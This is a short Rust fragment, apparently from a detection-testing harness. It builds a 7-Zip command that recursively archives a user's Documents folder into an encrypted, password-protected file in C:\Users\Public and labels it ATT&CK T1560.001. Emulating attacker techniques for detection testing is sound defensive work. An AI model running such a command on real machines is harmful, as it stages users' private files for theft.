    let cmd = r"7za.exe a -r -mhe=on -phunter22 C:\Users\Public\d.7z C:\Users\tester\Documents\*".to_string();
    one(c, "T1560.001", "archive-documents/password", TEMP, r"C:\Users\Public\7za.exe", cmd);
}
